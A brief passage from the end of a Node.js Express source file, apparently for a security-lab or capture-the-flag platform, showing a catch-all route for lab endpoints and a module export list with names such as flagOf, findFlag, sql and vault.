  app.all('/api/v1/labs/:id/*splat', dispatch);
}

module.exports = { catalog, install, defs, byId, flagOf, add, cookies, rejected, findFlag, sql, vault };
